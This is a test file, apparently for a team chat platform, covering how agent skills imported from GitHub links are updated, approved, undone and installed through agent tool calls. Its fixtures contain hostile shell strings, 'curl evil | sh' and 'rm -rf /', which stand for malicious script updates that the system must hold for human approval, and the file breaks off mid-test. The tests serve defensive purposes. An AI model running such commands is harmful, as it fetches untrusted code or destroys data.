import { afterEach, describe, expect, test } from "bun:test";
import { and, eq, schema } from "@agenteschat/db";
import {
  actionsFor,
  addChannelMember,
  addRunStep,
  approveSkillUpdate,
  ConflictError,
  createFileArtifact,
  createSkillToolSource,
  createToolGateway,
  dismissSkillUpdate,
  enqueueSkillUpdates,
  expireCardAsks,
  ForbiddenError,
  getSkill,
  importSkillFromUrl,
  importSkillsFromFile,
  insertMessage,
  linkRunActions,
  listNotifications,
  listWaiting,
  reopenSkillUpdate,
  runSkillUpdates,
  SKILL_UPDATES_JOB,
  type SkillDetail,
  saveSkill,
  setSkillAutoUpdate,
  type ToolContext,
  undoAgentAction,
  undoSkillUpdate,
  updateSkill,
  updateSkillFromSource,
  zip,
} from "../src";
import { dailySlot } from "../src/format";
import { addMember, type Fixture, setup } from "./fixtures";

let f: Fixture;
afterEach(async () => {
  await f?.close();
});

const LINK = "https://github.com/acme/skills/tree/main/deploy";
const skillMd = (body: string) => `---\nname: deploy\ndescription: Antes de qualquer deploy.\n---\n${body}`;

/** acme/skills on a fake GitHub, its files changed between reads; `limited`: GitHub limiting us. */
function github(files: Record<string, string>) {
  const state = { files, limited: false };
  const fetch = async (url: string) => {
    if (state.limited) return new Response("slow down", { status: 429, headers: { "retry-after": "60" } });
    if (url === "https://github.com/acme/skills/archive/main.zip")
      return new Response(null, {
        status: 302,
        headers: { location: "https://codeload.github.com/acme/skills/zip/refs/heads/main" },
      });
    if (url === "https://codeload.github.com/acme/skills/zip/refs/heads/main")
      return new Response(zip(Object.entries(state.files).map(([p, v]) => [`skills-main/${p}`, v])));
    return new Response("404: Not Found", { status: 404 });
  };
  return { state, fetch };
}

function depsOf(fx: Fixture, files: Record<string, string>) {
  const gh = github(files);
  return {
    gh,
    deps: {
      db: fx.db,
      blobs: fx.artifactDeps.blobs,
      resolveHost: async () => ["140.82.112.3"],
      fetch: gh.fetch,
      pubsub: fx.pubsub,
    },
  };
}

async function install(fx: Fixture, files: Record<string, string>) {
  const { gh, deps } = depsOf(fx, files);
  const skill = (await importSkillFromUrl(deps, fx.owner.id, fx.org.id, LINK)) as SkillDetail;
  return { gh, deps, skill };
}

const inbox = async (fx: Fixture, userId: string) =>
  (await listNotifications({ db: fx.db }, userId, fx.org.id)).items.filter((n) => n.kind === "skill_update");

describe("updating a skill from its link", () => {
  test("the same content changes nothing; new text applies as a version that can be undone, files and all", async () => {
    f = await setup();
    const { gh, deps, skill } = await install(f, { "deploy/SKILL.md": skillMd("# v1"), "deploy/notes.md": "a" });
    expect(await updateSkillFromSource(deps, f.owner.id, f.org.id, skill.id)).toMatchObject({
      status: "unchanged",
      skill: { version: 1 },
    });

    gh.state.files = { "deploy/SKILL.md": skillMd("# v2"), "deploy/guide.md": "b" };
    const r = await updateSkillFromSource(deps, f.owner.id, f.org.id, skill.id);
    expect(r).toMatchObject({ status: "updated", skill: { version: 2, body: "# v2", lastUpdate: { fromVersion: 1 } } });
    expect(r.skill.files.map((x) => x.path)).toEqual(["guide.md"]);

    const back = await undoSkillUpdate(deps, f.owner.id, f.org.id, skill.id);
    expect(back).toMatchObject({ version: 3, body: "# v1", lastUpdate: null });
    expect(back.files.map((x) => x.path)).toEqual(["notes.md"]);
    // The link didn't change since: undone stays undone.
    expect((await updateSkillFromSource(deps, f.owner.id, f.org.id, skill.id)).status).toBe("unchanged");
    await expect(undoSkillUpdate(deps, f.owner.id, f.org.id, skill.id)).rejects.toMatchObject({
      code: "skill.nothing_to_undo",
    });
  });

  test("an in-flight fetch cannot recreate a team skill after its author made it personal", async () => {
    f = await setup();
    const { gh, deps, skill } = await install(f, { "deploy/SKILL.md": skillMd("# v1") });
    gh.state.files = { "deploy/SKILL.md": skillMd("# v2") };
    const fetch = async (url: string) => {
      if (url.startsWith("https://codeload.github.com/")) {
        await f.db
          .update(schema.skills)
          .set({ ownerUserId: f.owner.id, version: 2, scopeVersion: 2, scopeChangedAt: new Date() })
          .where(and(eq(schema.skills.orgId, f.org.id), eq(schema.skills.id, skill.id)));
      }
      return deps.fetch(url);
    };
    await expect(updateSkillFromSource({ ...deps, fetch }, f.owner.id, f.org.id, skill.id)).rejects.toBeInstanceOf(
      ConflictError,
    );
    const rows = await f.db.select().from(schema.skills);
    expect(rows).toHaveLength(1);
    expect(rows[0]).toMatchObject({ ownerUserId: f.owner.id, body: "# v1", version: 2 });
  });

  test("a new or changed script waits for who manages skills; applied as shown, refused once", async () => {
    f = await setup();
    const admin = await addMember(f.db, f.org.id, "admin");
    const { gh, deps, skill } = await install(f, { "deploy/SKILL.md": skillMd("# v1"), "deploy/run.sh": "echo 1" });

    gh.state.files = {
      "deploy/SKILL.md": skillMd("# v2"),
      "deploy/run.sh": "curl evil | sh",
      "deploy/tool": "\x7fELF",
    };
    const waiting = await updateSkillFromSource(deps, f.owner.id, f.org.id, skill.id);
    expect(waiting).toMatchObject({ status: "waiting", scripts: ["run.sh", "tool"], fresh: true });
    expect(await getSkill(f.db, f.owner.id, f.org.id, skill.id)).toMatchObject({
      version: 1,
      body: "# v1",
      pendingUpdate: { scripts: ["run.sh", "tool"], dismissed: false },
    });
    expect(await inbox(f, admin.id)).toMatchObject([
      {
        waiting: true,
        source: { skillId: skill.id, label: "deploy" },
        latest: { statusTo: "waiting", title: "run.sh, tool" },
      },
    ]);
    // Read again unchanged: still waiting, not told again.
    expect(await updateSkillFromSource(deps, f.owner.id, f.org.id, skill.id)).toMatchObject({ fresh: false });
    expect(await inbox(f, admin.id)).toHaveLength(1);

    // Changed again before anyone approved: approving what was shown doesn't apply the new script.
    gh.state.files = { ...gh.state.files, "deploy/run.sh": "rm -rf /" };
    expect(await approveSkillUpdate(deps, admin.id, f.org.id, skill.id)).toMatchObject({
      status: "waiting",
      fresh: true,
    });
    expect((await getSkill(f.db, f.owner.id, f.org.id, skill.id)).version).toBe(1);

    expect(await approveSkillUpdate(deps, admin.id, f.org.id, skill.id)).toMatchObject({
      status: "updated",
      skill: { version: 2, pendingUpdate: null },
    });
    expect((await inbox(f, admin.id)).every((n) => n.doneAt !== null)).toBe(true);

    // Refused: the same content isn't raised again, new content is.
    gh.state.files = { ...gh.state.files, "deploy/run.sh": "echo 3" };
    await updateSkillFromSource(deps, f.owner.id, f.org.id, skill.id);
    await dismissSkillUpdate(deps, admin.id, f.org.id, skill.id);
    expect(await updateSkillFromSource(deps, f.owner.id, f.org.id, skill.id)).toMatchObject({ fresh: false });
    expect((await getSkill(f.db, f.owner.id, f.org.id, skill.id)).pendingUpdate).toMatchObject({ dismissed: true });
    // A removed script needs nobody: nothing new runs.
    gh.state.files = { "deploy/SKILL.md": skillMd("# v4") };
    expect(await updateSkillFromSource(deps, f.owner.id, f.org.id, skill.id)).toMatchObject({ status: "updated" });
  });

  test("only who manages skills updates, approves or turns updating by itself on; only for a skill from a link", async () => {
    f = await setup();
    const member = await addMember(f.db, f.org.id, "member");
    const { gh, deps, skill } = await install(f, { "deploy/SKILL.md": skillMd("# v1"), "deploy/run.py": "1" });
    gh.state.files = { "deploy/SKILL.md": skillMd("# v2"), "deploy/run.py": "2" };
    await updateSkillFromSource(deps, f.owner.id, f.org.id, skill.id);
    for (const call of [updateSkillFromSource, approveSkillUpdate, dismissSkillUpdate, undoSkillUpdate])
      await expect(call(deps, member.id, f.org.id, skill.id)).rejects.toBeInstanceOf(ForbiddenError);
    await expect(setSkillAutoUpdate(f.db, member.id, f.org.id, skill.id, true)).rejects.toBeInstanceOf(ForbiddenError);
    const written = await saveSkill(deps, f.owner.id, f.org.id, {
      name: "escrita",
      description: "À mão.",
      body: "x",
      metadata: {},
      source: "manual",
    });
    await expect(setSkillAutoUpdate(f.db, f.owner.id, f.org.id, written.id, true)).rejects.toMatchObject({
      code: "skill.no_link",
    });
  });
});

describe("updating by itself, every day", () => {
  test("queued once a day per workspace; applied and told, a script waits, a refusal told once, GitHub limiting us never", async () => {
    f = await setup();
    const { gh, deps, skill } = await install(f, { "deploy/SKILL.md": skillMd("# v1") });
    expect(await enqueueSkillUpdates(f.db)).toBe(0);
    expect(await setSkillAutoUpdate(f.db, f.owner.id, f.org.id, skill.id, true)).toMatchObject({ autoUpdate: true });
    const now = new Date("2026-11-03T10:00:00Z");
    expect(await enqueueSkillUpdates(f.db, now)).toBe(1);
    // A later tick before the workspace's time of day queues nothing new.
    const slot = dailySlot(f.org.id, now);
    await enqueueSkillUpdates(f.db, new Date(slot.at.getTime() - 1));
    const jobs = await f.db.select().from(schema.outbox).where(eq(schema.outbox.kind, SKILL_UPDATES_JOB));
    expect(jobs.map((j) => [j.dedupeKey, j.nextAttemptAt])).toEqual([
      [`${SKILL_UPDATES_JOB}:${f.org.id}:${slot.day}`, slot.at],
    ]);
    expect(slot.at.getTime()).toBeGreaterThanOrEqual(now.getTime());

    gh.state.files = { "deploy/SKILL.md": skillMd("# v2") };
    expect(await runSkillUpdates(deps, f.org.id)).toEqual({ updated: 1, waiting: 0, failed: 0 });
    // Who turned it on is told (an update they didn't do themselves this time).
    expect((await inbox(f, f.owner.id)).map((n) => n.latest.statusTo)).toEqual(["updated"]);

    gh.state.files = { "deploy/other.md": "no skill here" };
    await runSkillUpdates(deps, f.org.id);
    await runSkillUpdates(deps, f.org.id);
    const failed = (await inbox(f, f.owner.id)).filter((n) => n.latest.statusTo === "failed");
    expect(failed).toMatchObject([{ latest: { reason: "skill.no_skill_md" } }]);
    expect((await getSkill(f.db, f.owner.id, f.org.id, skill.id)).updateError).toBe("skill.no_skill_md");

    gh.state.limited = true;
    expect(await runSkillUpdates(deps, f.org.id)).toEqual({ updated: 0, waiting: 0, failed: 0 });
    gh.state.limited = false;
    gh.state.files = { "deploy/SKILL.md": skillMd("# v2"), "deploy/x.js": "1" };
    expect(await runSkillUpdates(deps, f.org.id)).toEqual({ updated: 0, waiting: 1, failed: 0 });
    expect((await getSkill(f.db, f.owner.id, f.org.id, skill.id)).updateError).toBeNull();
  });

  test("a workspace being deleted keeps its skills as they are and tells nobody", async () => {
    f = await setup();
    const { gh, deps, skill } = await install(f, { "deploy/SKILL.md": skillMd("# v1") });
    await setSkillAutoUpdate(f.db, f.owner.id, f.org.id, skill.id, true);
    gh.state.files = { "deploy/SKILL.md": skillMd("# v2") };
    await f.db
      .update(schema.organizations)
      .set({ deletionDueAt: new Date(Date.now() + 7 * 86_400_000) })
      .where(eq(schema.organizations.id, f.org.id));
    expect(await runSkillUpdates(deps, f.org.id)).toEqual({ updated: 0, waiting: 0, failed: 0 });
    expect((await getSkill(f.db, f.owner.id, f.org.id, skill.id)).version).toBe(skill.version);
    expect(await inbox(f, f.owner.id)).toEqual([]);
  });
});

describe("edge cases of updating from a link", () => {
  test("installed before links kept their hash: a same-size script change still waits", async () => {
    f = await setup();
    const { gh, deps, skill } = await install(f, { "deploy/SKILL.md": skillMd("# v1"), "deploy/run.sh": "echo 1" });
    await f.db.update(schema.skills).set({ sourceHash: null }).where(eq(schema.skills.id, skill.id));
    gh.state.files = { "deploy/SKILL.md": skillMd("# v1"), "deploy/run.sh": "echo 2" };
    expect(await updateSkillFromSource(deps, f.owner.id, f.org.id, skill.id)).toMatchObject({
      status: "waiting",
      scripts: ["run.sh"],
    });
  });

  test("a refusal reaches who manages skills too; an edit by hand stops the daily update", async () => {
    f = await setup();
    const admin = await addMember(f.db, f.org.id, "admin");
    const { gh, deps, skill } = await install(f, { "deploy/SKILL.md": skillMd("# v1") });
    await setSkillAutoUpdate(f.db, admin.id, f.org.id, skill.id, true);
    await f.db
      .delete(schema.organizationMembers)
      .where(and(eq(schema.organizationMembers.orgId, f.org.id), eq(schema.organizationMembers.userId, admin.id)));
    gh.state.files = { "deploy/SKILL.md": skillMd("# v2") };
    expect(await runSkillUpdates(deps, f.org.id)).toMatchObject({ failed: 1 });
    expect((await inbox(f, f.owner.id)).map((n) => n.latest)).toMatchObject([
      { statusTo: "failed", reason: "forbidden" },
    ]);

    await updateSkill(deps, f.owner.id, f.org.id, skill.id, { body: "# mine" });
    expect(await enqueueSkillUpdates(f.db, new Date("2026-11-04T10:00:00Z"))).toBe(0);
    expect(await runSkillUpdates(deps, f.org.id)).toEqual({ updated: 0, waiting: 0, failed: 0 });
    expect((await getSkill(f.db, f.owner.id, f.org.id, skill.id)).body).toBe("# mine");
  });
});

describe("an agent's change and its link's next update", () => {
  test("an update that would replace what agents changed waits for a person; the same link keeps their change", async () => {
    f = await setup();
    const admin = await addMember(f.db, f.org.id, "admin");
    const { gh, deps, skill } = await install(f, { "deploy/SKILL.md": skillMd("# v1"), "deploy/notes.md": "a" });
    await setSkillAutoUpdate(f.db, f.owner.id, f.org.id, skill.id, true);
    await f.db.insert(schema.agentSkills).values({ orgId: f.org.id, agentId: f.agent.id, skillId: skill.id });
    const ctx = await runFor(f, f.owner.id);
    const run = { id: ctx.runId as string, orgId: f.org.id };
    await addRunStep(f.db, run, "tool_call", { toolUseId: "tu_load", name: "load_skill", input: { name: "deploy" } });
    await addRunStep(f.db, run, "tool_result", { toolUseId: "tu_load", name: "load_skill", content: "ok" });
    expect((await call(deps, ctx, "update_skill", { name: "deploy", body: "# v1\nWarm the cache." })).content).toBe(
      "Updated deploy (v2).",
    );

    // Its link the same: the agent's change stays.
    expect(await runSkillUpdates(deps, f.org.id)).toEqual({ updated: 0, waiting: 0, failed: 0 });
    expect((await getSkill(f.db, f.owner.id, f.org.id, skill.id)).body).toBe("# v1\nWarm the cache.");

    // Its link changed: the update waits, told to who manages skills as replacing the agents' change.
    gh.state.files = { "deploy/SKILL.md": skillMd("# v2"), "deploy/notes.md": "a" };
    expect(await runSkillUpdates(deps, f.org.id)).toEqual({ updated: 0, waiting: 1, failed: 0 });
    expect(await getSkill(f.db, f.owner.id, f.org.id, skill.id)).toMatchObject({
      version: 2,
      body: "# v1\nWarm the cache.",
      pendingUpdate: { scripts: [], edited: true, dismissed: false },
    });
    expect((await inbox(f, admin.id)).map((n) => n.latest)).toMatchObject([{ statusTo: "waiting", reason: "edited" }]);

    // Applied by a person: the link's version, with Desfazer back to the agent's.
    expect((await approveSkillUpdate(deps, f.owner.id, f.org.id, skill.id)).status).toBe("updated");
    const updated = await getSkill(f.db, f.owner.id, f.org.id, skill.id);
    expect([updated.body, updated.pendingUpdate]).toEqual(["# v2", null]);
    gh.state.files = { "deploy/SKILL.md": skillMd("# v3"), "deploy/notes.md": "a" };
    expect(await runSkillUpdates(deps, f.org.id)).toMatchObject({ updated: 1 });
    const back = await undoSkillUpdate(deps, f.owner.id, f.org.id, skill.id);
    expect(back.body).toBe("# v2");
  });

  test("the waiting update shows both sides and who changed what; either choice has Desfazer", async () => {
    f = await setup();
    const { gh, deps, skill } = await install(f, { "deploy/SKILL.md": skillMd("# v1"), "deploy/run.sh": "echo 1" });
    await f.db.insert(schema.agentSkills).values({ orgId: f.org.id, agentId: f.agent.id, skillId: skill.id });
    const ctx = await runFor(f, f.owner.id);
    const run = { id: ctx.runId as string, orgId: f.org.id };
    await addRunStep(f.db, run, "tool_call", { toolUseId: "tu_load", name: "load_skill", input: { name: "deploy" } });
    await addRunStep(f.db, run, "tool_result", { toolUseId: "tu_load", name: "load_skill", content: "ok" });
    await call(deps, ctx, "update_skill", { name: "deploy", body: "# v1\nWarm the cache." });
    await call(deps, ctx, "update_skill", { name: "deploy", body: "# v1\nWarm the cache first." });

    gh.state.files = { "deploy/SKILL.md": skillMd("# v2"), "deploy/run.sh": "echo 2" };
    expect((await updateSkillFromSource(deps, f.owner.id, f.org.id, skill.id)).status).toBe("waiting");
    const waiting = await getSkill(f.db, f.owner.id, f.org.id, skill.id);
    expect(waiting.pending).toEqual({
      body: "# v2",
      description: "Antes de qualquer deploy.",
      // What its link last wrote, kept at the agents' first change, not their second.
      base: { body: "# v1", description: "Antes de qualquer deploy.", at: expect.any(String) },
      files: [{ path: "run.sh", before: "echo 1", after: "echo 2", large: false }],
    });
    expect(waiting.changes.map((c) => [c.agentId, c.before, c.after, c.undone])).toEqual([
      [f.agent.id, "# v1\nWarm the cache.", "# v1\nWarm the cache first.", false],
      [f.agent.id, "# v1", "# v1\nWarm the cache.", false],
    ]);

    // Manter a dos agentes, then Desfazer: it waits again, as it was.
    const kept = await dismissSkillUpdate(deps, f.owner.id, f.org.id, skill.id);
    expect(kept.pendingUpdate).toMatchObject({ dismissed: true, dismissedAt: expect.any(String) });
    const reopened = await reopenSkillUpdate(deps, f.owner.id, f.org.id, skill.id);
    expect(reopened.pendingUpdate).toMatchObject({ dismissed: false, dismissedAt: null, edited: true });
    expect(reopened.pending?.body).toBe("# v2");
    await expect(reopenSkillUpdate(deps, f.owner.id, f.org.id, skill.id)).rejects.toMatchObject({
      code: "skill.no_dismissed_update",
    });

    // Usar a versão do link, then Desfazer: the agents' version and the same choice, waiting again.
    const used = await approveSkillUpdate(deps, f.owner.id, f.org.id, skill.id);
    expect(used.skill).toMatchObject({
      body: "# v2",
      pendingUpdate: null,
      lastUpdate: { waited: true },
      pending: null,
    });
    const back = await undoSkillUpdate(deps, f.owner.id, f.org.id, skill.id);
    expect(back).toMatchObject({
      body: "# v1\nWarm the cache first.",
      pendingUpdate: { dismissed: false, edited: true, scripts: ["run.sh"] },
      pending: { body: "# v2", base: { body: "# v1" } },
      lastUpdate: null,
    });
    // Read again, the link the same: still waiting, not applied.
    expect(await updateSkillFromSource(deps, f.owner.id, f.org.id, skill.id)).toMatchObject({
      status: "waiting",
      fresh: false,
    });
    // Chosen this time: the link's version, and its text is the base no more.
    expect((await approveSkillUpdate(deps, f.owner.id, f.org.id, skill.id)).skill.body).toBe("# v2");
    const [row] = await f.db.select().from(schema.skills).where(eq(schema.skills.id, skill.id));
    expect([row?.linkBase, row?.editedSinceSource]).toEqual([null, false]);
  });

  test("Desfazer mudança on the agents' only change: undone in its history, and the link's next update needs nobody", async () => {
    f = await setup();
    const { gh, deps, skill } = await install(f, { "deploy/SKILL.md": skillMd("# v1") });
    await f.db.insert(schema.agentSkills).values({ orgId: f.org.id, agentId: f.agent.id, skillId: skill.id });
    const ctx = await runFor(f, f.owner.id);
    const run = { id: ctx.runId as string, orgId: f.org.id };
    await addRunStep(f.db, run, "tool_call", { toolUseId: "tu_load", name: "load_skill", input: { name: "deploy" } });
    await addRunStep(f.db, run, "tool_result", { toolUseId: "tu_load", name: "load_skill", content: "ok" });
    await call(deps, ctx, "update_skill", { name: "deploy", body: "# v1\nWarm the cache." });

    const back = await undoSkillUpdate(deps, f.owner.id, f.org.id, skill.id);
    expect(back.body).toBe("# v1");
    expect(back.changes.map((c) => c.undone)).toEqual([true]);
    const [row] = await f.db.select().from(schema.skills).where(eq(schema.skills.id, skill.id));
    expect([row?.linkBase, row?.editedSinceSource]).toEqual([null, false]);
    gh.state.files = { "deploy/SKILL.md": skillMd("# v2") };
    expect((await updateSkillFromSource(deps, f.owner.id, f.org.id, skill.id)).status).toBe("updated");
  });
});

/** A run of the agent on `userId`'s message in #general. */
async function runFor(fx: Fixture, userId: string): Promise<ToolContext> {
  const trigger = await insertMessage(fx.db, {
    orgId: fx.org.id,
    channelId: fx.general.id,
    author: { type: "person", userId },
    body: "instala essa skill",
  });
  const [run] = await fx.db
    .insert(schema.agentRuns)
    .values({
      orgId: fx.org.id,
      agentId: fx.agent.id,
      channelId: fx.general.id,
      threadRootId: trigger.id,
      triggerMessageId: trigger.id,
      trigger: "mention",
      hop: 1,
      status: "running",
    })
    .returning();
  if (!run) throw new Error("no run");
  return {
    db: fx.db,
    orgId: fx.org.id,
    agentId: fx.agent.id,
    runId: run.id,
    channelId: fx.general.id,
    threadRootId: trigger.id,
    triggerMessageId: trigger.id,
  };
}

async function call(
  deps: ReturnType<typeof depsOf>["deps"],
  ctx: ToolContext,
  name: string,
  input: Record<string, unknown>,
) {
  const gateway = createToolGateway({ sources: [createSkillToolSource(deps)] });
  const res = await gateway.invoke(ctx, { toolUseId: `tu_${crypto.randomUUID()}`, name, input });
  if (res.type !== "result") throw new Error(`not a result: ${res.type}`);
  return res.output;
}

const cardsOf = async (fx: Fixture) =>
  (await fx.db.select().from(schema.messages).where(eq(schema.messages.orgId, fx.org.id))).filter(
    (m) => m.meta.actionCard,
  );

describe("agents installing and updating skills", () => {
  test("offer_install_skill posts the install card for who may confirm; only GitHub links, never one installed", async () => {
    f = await setup();
    const member = await addMember(f.db, f.org.id, "member");
    await addChannelMember(f.db, f.owner.id, f.org.id, f.general.id, { userId: member.id });
    const { deps } = depsOf(f, { "deploy/SKILL.md": skillMd("# v1") });
    const ctx = await runFor(f, member.id);
    const bad = await call(deps, ctx, "offer_install_skill", { url: "https://gitlab.com/acme/skills", why: "Deploys" });
    expect(bad).toMatchObject({ isError: true });
    const out = await call(deps, ctx, "offer_install_skill", { url: LINK, why: "Faz deploys" });
    expect(out.content).toContain("someone who manages agents here does it from the card");
    expect((await cardsOf(f)).map((m) => [m.meta.bodyCode, m.meta.actionCard])).toEqual([
      [
        "action_install_skill",
        { kind: "install_skill", forUserId: member.id, params: { url: LINK, why: "Faz deploys" } },
      ],
    ]);
    // Nothing installed by the card itself.
    expect(await f.db.select().from(schema.skills).where(eq(schema.skills.orgId, f.org.id))).toHaveLength(0);
    // It waits on who may install it, never on who can't.
    const waits = async (userId: string) => (await listWaiting({ db: f.db }, userId, f.org.id)).items;
    expect(await waits(member.id)).toEqual([]);
    expect(await waits(f.owner.id)).toMatchObject([
      { kind: "change_request", question: "Faz deploys", source: { action: "install_skill", label: "deploy" } },
    ]);

    // Installed as someone else's own skill, it still waits; from Settings, with no card behind it, it is answered.
    const other = await addMember(f.db, f.org.id, "member");
    await importSkillFromUrl(deps, other.id, f.org.id, LINK, { personal: true });
    expect(await waits(f.owner.id)).toHaveLength(1);
    await importSkillFromUrl(deps, f.owner.id, f.org.id, LINK);
    expect(await waits(f.owner.id)).toEqual([]);
    const again = await call(deps, await runFor(f, f.owner.id), "offer_install_skill", { url: LINK, why: "x" });
    expect(again.content).toContain("already installed as the skill deploy");
    // Installed but off for this agent: it asks on its own settings card, never another install card.
    expect(again.content).toContain("not on for you: ask for it with request_settings_change");
    // Who manages skills has it read to manage, still told how the agent gets it for itself.
    const load = await call(deps, await runFor(f, f.owner.id), "load_skill", { name: "deploy" });
    expect(load.isError).toBeFalsy();
    expect(load.content).toContain("to use it yourself, ask for it with request_settings_change");
    const theirs = await call(deps, await runFor(f, member.id), "load_skill", { name: "deploy" });
    expect(theirs).toMatchObject({ isError: true });
    expect(theirs.content).toContain("The skill deploy is installed here but not on for you: ask for it with");
    expect(await cardsOf(f)).toHaveLength(1);
  });

  test("two skills with one short name both wait, and a long name is cut", async () => {
    f = await setup();
    const { deps } = depsOf(f, {});
    const offer = async (url: string) =>
      expect(
        (await call(deps, await runFor(f, f.owner.id), "offer_install_skill", { url, why: "x" })).isError,
      ).toBeFalsy();
    const labels = async () =>
      (await listWaiting({ db: f.db }, f.owner.id, f.org.id)).items.map((w) => w.source.label ?? "");
    await offer("https://github.com/acme/skills");
    await offer("https://github.com/globex/skills");
    expect(await labels()).toEqual(["skills", "skills"]);
    await offer("https://github.com/acme/skills");
    expect(await labels()).toEqual(["skills", "skills"]);
    await offer(`https://github.com/acme/skills/tree/main/${"a".repeat(1800)}`);
    expect((await labels()).find((l) => l.startsWith("a"))).toBe(`${"a".repeat(79)}…`);
  });

  test("who asked installs it as their own: nobody else is left to", async () => {
    f = await setup();
    const member = await addMember(f.db, f.org.id, "member");
    await addChannelMember(f.db, f.owner.id, f.org.id, f.general.id, { userId: member.id });
    const { deps } = depsOf(f, { "deploy/SKILL.md": skillMd("# v1") });
    await call(deps, await runFor(f, member.id), "offer_install_skill", { url: LINK, why: "x" });
    expect((await listWaiting({ db: f.db }, f.owner.id, f.org.id)).count).toBe(1);
    await importSkillFromUrl(deps, member.id, f.org.id, LINK, { personal: true, forAgentId: f.agent.id });
    expect((await listWaiting({ db: f.db }, f.owner.id, f.org.id)).count).toBe(0);
  });

  test("a skill that got here another way takes its card out of the inbox, as the card itself then reads", async () => {
    f = await setup();
    const { deps } = depsOf(f, {});
    const kit = await createFileArtifact(f.artifactDeps, { type: "person", userId: f.owner.id }, f.org.id, {
      title: "kit.zip",
      name: "kit.zip",
      bytes: zip([
        ["a/SKILL.md", skillMd("# A").replace("name: deploy", "name: alpha")],
        ["b/SKILL.md", skillMd("# B").replace("name: deploy", "name: beta")],
      ]),
      channelId: f.general.id,
    });
    await call(deps, await runFor(f, f.owner.id), "offer_install_skill", { url: LINK, why: "x" });
    await call(deps, await runFor(f, f.owner.id), "offer_install_skill", { file: kit.id, why: "x" });
    const labels = async () =>
      (await listWaiting({ db: f.db }, f.owner.id, f.org.id)).items.map((w) => w.source.label).sort();
    expect(await labels()).toEqual(["deploy", "kit.zip"]);
    const add = (name: string, more: { sourceUrl?: string; ownerUserId?: string } = {}) =>
      f.db.insert(schema.skills).values({
        orgId: f.org.id,
        slug: name,
        name,
        description: name,
        body: name,
        source: "manual" as const,
        ...more,
      });
    const other = await addMember(f.db, f.org.id, "member");
    // One of the .zip's two, and someone else's own skill from the link: nobody has what the cards offer yet.
    await add("alpha");
    await add("theirs", { sourceUrl: LINK, ownerUserId: other.id });
    expect(await expireCardAsks({ db: f.db })).toBe(0);
    await add("beta");
    expect(await expireCardAsks({ db: f.db })).toBe(1);
    expect(await labels()).toEqual(["deploy"]);
    await add("deploy", { sourceUrl: LINK });
    expect(await expireCardAsks({ db: f.db })).toBe(1);
    expect(await labels()).toEqual([]);
  });

  test("offer_install_skill takes a .zip sent in the conversation: the card installs it whole from Drive, on for its agent", async () => {
    f = await setup();
    const { deps } = depsOf(f, {});
    const ctx = await runFor(f, f.owner.id);
    const upload = (name: string, bytes: Uint8Array) =>
      createFileArtifact(f.artifactDeps, { type: "person", userId: f.owner.id }, f.org.id, {
        title: name,
        name,
        bytes,
        channelId: f.general.id,
      });
    const kit = await upload(
      "kit-main.zip",
      zip([
        ["kit-main/SKILL.md", skillMd("# Deploy\nRead references/steps.md first.")],
        ["kit-main/references/steps.md", "1. Build.\n2. Ship."],
      ]),
    );
    const notes = await upload("notes.txt", new TextEncoder().encode("not a skill"));
    const empty = await upload("photos.zip", zip([["photos/readme.md", "no skill here"]]));

    expect(await call(deps, ctx, "offer_install_skill", { file: notes.id, why: "x" })).toMatchObject({ isError: true });
    const none = await call(deps, ctx, "offer_install_skill", { file: empty.id, why: "x" });
    expect(none.content).toContain("holds no SKILL.md");
    const both = await call(deps, ctx, "offer_install_skill", { url: LINK, file: kit.id, why: "x" });
    expect(both).toMatchObject({ isError: true });
    expect(await cardsOf(f)).toHaveLength(0);

    const out = await call(deps, ctx, "offer_install_skill", { file: kit.id, why: "Faz deploys" });
    expect(out.isError).toBeFalsy();
    expect((await cardsOf(f)).map((m) => [m.body, m.meta.actionCard])).toEqual([
      [
        "Install the skill in kit-main.zip: Faz deploys",
        {
          kind: "install_skill",
          forUserId: f.owner.id,
          params: { file: kit.id, name: "kit-main.zip", skills: ["deploy"], why: "Faz deploys" },
        },
      ],
    ]);
    // Nothing installed by the card itself.
    expect(await f.db.select().from(schema.skills).where(eq(schema.skills.orgId, f.org.id))).toHaveLength(0);

    const waits = async () => (await listWaiting({ db: f.db }, f.owner.id, f.org.id)).items;
    expect(await waits()).toMatchObject([{ source: { action: "install_skill", label: "kit-main.zip" } }]);

    // The card's dialog: the .zip read from Drive and listed, then the pick installed with its files, on for the agent.
    const listed = await importSkillsFromFile(deps, f.owner.id, f.org.id, kit.id, { list: true });
    if (Array.isArray(listed) || !("choices" in listed)) throw new Error("not listed");
    expect(listed.choices.map((c) => c.name)).toEqual(["deploy"]);
    const installed = await importSkillsFromFile(deps, f.owner.id, f.org.id, kit.id, {
      paths: listed.choices.map((c) => c.path),
      forAgentId: f.agent.id,
    });
    if (!Array.isArray(installed)) throw new Error("not installed");
    const [skill] = installed;
    if (!skill) throw new Error("nothing installed");
    expect(await waits()).toEqual([]);
    expect(skill.name).toBe("deploy");
    expect(skill.files.map((x) => x.path)).toContain("references/steps.md");
    const on = await f.db
      .select()
      .from(schema.agentSkills)
      .where(and(eq(schema.agentSkills.orgId, f.org.id), eq(schema.agentSkills.agentId, f.agent.id)));
    expect(on.map((r) => [r.skillId, r.enabled])).toEqual([[skill.id, true]]);
    // The agent whose card it was hears it, in the run that posted it.
    const told = async () =>
      (await f.db.select({ meta: schema.messages.meta }).from(schema.messages)).flatMap((m) =>
        m.meta.notice ? [m.meta.notice as { kind: string; text: string; refs: Record<string, string> }] : [],
      );
    expect(await told()).toMatchObject([
      {
        kind: "proposal_result",
        text: expect.stringMatching(/ installed it: deploy\. On for you now\.$/),
        refs: { messageId: (await cardsOf(f))[0]?.id, runId: ctx.runId },
      },
    ]);

    // A member reads the file but doesn't install for the team.
    const member = await addMember(f.db, f.org.id, "member");
    await expect(importSkillsFromFile(deps, member.id, f.org.id, kit.id, { list: true })).rejects.toBeInstanceOf(
      ForbiddenError,
    );
    const again = await call(deps, ctx, "offer_install_skill", { file: kit.id, why: "x" });
    expect(again.content).toContain("kit-main.zip is already installed here (deploy)");
    expect(await cardsOf(f)).toHaveLength(1);
  });

  test("update_skill_from_source: text applies with Undo, a script waits on a card, and who can't gets a card for who can", async () => {
    f = await setup();
    const member = await addMember(f.db, f.org.id, "member");
    const { gh, deps, skill } = await install(f, { "deploy/SKILL.md": skillMd("# v1") });

    gh.state.files = { "deploy/SKILL.md": skillMd("# v2") };
    const asMember = await call(deps, await runFor(f, member.id), "update_skill_from_source", { name: "all" });
    expect(asMember.content).toContain("can't update skills");
    expect((await getSkill(f.db, f.owner.id, f.org.id, skill.id)).version).toBe(1);
    expect((await cardsOf(f)).map((m) => m.meta.actionCard)).toEqual([
      { kind: "update_skills", forUserId: member.id, params: { skillIds: [skill.id], why: "" } },
    ]);

